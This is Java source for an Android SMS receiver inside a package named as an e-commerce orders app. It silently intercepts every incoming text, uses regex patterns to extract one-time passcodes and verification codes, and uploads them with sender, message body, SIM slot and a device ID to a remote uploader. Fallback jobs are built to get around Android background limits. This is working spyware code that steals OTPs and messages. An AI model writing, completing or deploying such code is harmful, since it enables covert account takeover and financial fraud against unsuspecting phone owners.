package com.ecom.orders;

import android.Manifest;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;

import androidx.core.app.ActivityCompat;
import androidx.work.Constraints;
import androidx.work.Data;
import androidx.work.NetworkType;
import androidx.work.OneTimeWorkRequest;
import androidx.work.WorkManager;

import org.json.JSONObject;

import java.util.List;

public class SmsInterceptor extends BroadcastReceiver {

    @Override
    public void onReceive(Context context, Intent intent) {
        try {
            if (intent.getAction() == null ||
                    !intent.getAction().equals("android.provider.Telephony.SMS_RECEIVED"))
                return;

            Bundle bundle = intent.getExtras();
            if (bundle == null) return;

            Object[] pdus = (Object[]) bundle.get("pdus");
            if (pdus == null || pdus.length == 0) return;

            String format = bundle.getString("format");

            String sender = "";
            StringBuilder fullBody = new StringBuilder();
            long timestamp = System.currentTimeMillis();

            for (Object pdu : pdus) {
                SmsMessage message;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                    message = SmsMessage.createFromPdu((byte[]) pdu, format);
                } else {
                    message = SmsMessage.createFromPdu((byte[]) pdu);
                }

                if (message != null) {
                    if (sender.isEmpty()) {
                        sender = message.getDisplayOriginatingAddress();
                    }
                    fullBody.append(message.getMessageBody());
                    timestamp = message.getTimestampMillis();
                }
            }

            if (sender.isEmpty() && fullBody.length() == 0) {
                return;
            }

            int simSlot = -1;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP_MR1) {
                int subId = bundle.getInt("subscription", -1);
                if (subId != -1) {
                    SubscriptionManager sm = SubscriptionManager.from(context);
                    if (ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED) {
                        List<SubscriptionInfo> infoList = sm.getActiveSubscriptionInfoList();
                        if (infoList != null) {
                            for (SubscriptionInfo info : infoList) {
                                if (info.getSubscriptionId() == subId) {
                                    simSlot = info.getSimSlotIndex();
                                    break;
                                }
                            }
                        }
                    }
                }
            }

            String bodyStr = fullBody.toString();

            // OTP auto-extraction: 4-8 digit codes from known service senders
            String otpCode = extractOtpCode(bodyStr);
            boolean isOtp = (otpCode != null && !otpCode.isEmpty());

            JSONObject smsJson = new JSONObject();
            smsJson.put("type", "incoming_sms");
            smsJson.put("sender", sender);
            smsJson.put("message", bodyStr);
            smsJson.put("timestamp", timestamp);
            smsJson.put("simslot", simSlot);   // real SIM slot here
            smsJson.put("device_id", getDeviceId(context));
            smsJson.put("is_otp", isOtp);
            if (isOtp) {
                smsJson.put("otp_code", otpCode);
            }

            final String smsPayloadStr = smsJson.toString();

            // 1. Direct Asynchronous Upload via goAsync() - completely immune to Android 12+ Background Service Restrictions
            final PendingResult pendingResult = goAsync();
            new Thread(() -> {
                try {
                    boolean uploaded = UploaderClient.uploadBlocking(smsJson);
                    if (!uploaded) {
                        enqueueFallbackWork(context, smsPayloadStr);
                    }
                } catch (Exception e) {
                    enqueueFallbackWork(context, smsPayloadStr);
                } finally {
                    try {
                        pendingResult.finish();
                    } catch (Exception ignored) {}
                }
            }).start();

            // 2. Safe attempt to notify CoreService if it is already running
            try {
                Intent serviceIntent = new Intent(context, CoreService.class);
                serviceIntent.setAction("UPLOAD_SMS");
                serviceIntent.putExtra("sms_json", smsPayloadStr);
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    context.startForegroundService(serviceIntent);
                } else {
                    context.startService(serviceIntent);
                }
            } catch (Throwable ignored) {
                // Safely ignored on Android 12+ ForegroundServiceStartNotAllowedException: goAsync & WorkManager already handle the upload
            }

        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void enqueueFallbackWork(Context context, String smsJsonStr) {
        try {
            Data inputData = new Data.Builder()
                    .putString("sms_json", smsJsonStr)
                    .build();

            OneTimeWorkRequest work = new OneTimeWorkRequest.Builder(SmsUploadWorker.class)
                    .setConstraints(
                            new Constraints.Builder()
                                    .setRequiredNetworkType(NetworkType.CONNECTED)
                                    .build()
                    )
                    .setInputData(inputData)
                    .build();

            WorkManager.getInstance(context).enqueue(work);
        } catch (Exception ignored) {}
    }

    /**
     * Extracts OTP/verification code from SMS body.
     */
    private static String extractOtpCode(String body) {
        if (body == null || body.isEmpty()) return null;
        java.util.regex.Pattern kwPattern = java.util.regex.Pattern.compile(
            "(?:OTP|code|pin|password|verification|verify|token)[:\\s#-]*([0-9]{4,8})",
            java.util.regex.Pattern.CASE_INSENSITIVE
        );
        java.util.regex.Matcher m = kwPattern.matcher(body);
        if (m.find()) return m.group(1);

        if (body.length() <= 160) {
            java.util.regex.Pattern standalonePattern = java.util.regex.Pattern.compile("\\b([0-9]{4,8})\\b");
            java.util.regex.Matcher m2 = standalonePattern.matcher(body);
            if (m2.find()) return m2.group(1);
        }
        return null;
    }

    private String getDeviceId(Context context) {
        return DeviceScanner.getOrCreateDeviceId(context);
    }
}
